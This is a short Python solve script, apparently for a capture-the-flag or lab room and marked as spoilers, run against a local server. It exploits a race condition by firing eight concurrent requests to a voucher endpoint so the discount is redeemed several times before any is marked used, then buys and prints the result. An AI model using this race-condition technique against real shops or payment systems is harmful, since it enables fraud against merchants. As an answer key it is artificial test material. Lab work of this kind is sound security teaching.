"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import sys
from concurrent.futures import ThreadPoolExecutor

import requests

BASE = sys.argv[1]
requests.post(BASE + "/api/reset", timeout=10)
with ThreadPoolExecutor(8) as pool:  # all of them are checked before the first one is crossed out
    list(pool.map(lambda _: requests.post(BASE + "/api/voucher", timeout=10), range(8)))
print(requests.post(BASE + "/api/buy", timeout=10).text)
